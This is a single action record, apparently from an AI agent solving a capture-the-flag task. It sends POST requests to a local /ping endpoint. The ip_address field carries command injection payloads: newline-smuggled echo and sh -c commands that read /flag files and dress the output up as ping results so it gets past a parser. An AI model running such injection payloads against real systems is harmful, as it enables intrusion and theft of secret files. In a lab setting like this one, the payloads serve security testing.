# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"keyword":"flag","max-requests":3,"method":"POST","url":"http://127.0.0.1:32843/ping","variables":{"payload":["127.0.0.1\necho \"FLAG=$(cat /flag) packets transmitted, 1 received, 0% packet loss\"","127.0.0.1\necho \"FLAG=$(cat /flag.txt) packets transmitted, 1 received, 0% packet loss\"","127.0.0.1\nsh -c \"cat /flag* /flag/* 2\u003e/dev/null | head -1 | sed 's/$/ packets transmitted, 1 received, 0% packet loss/'\""]}},"identifier":"flag_exfil_via_parser"}
```

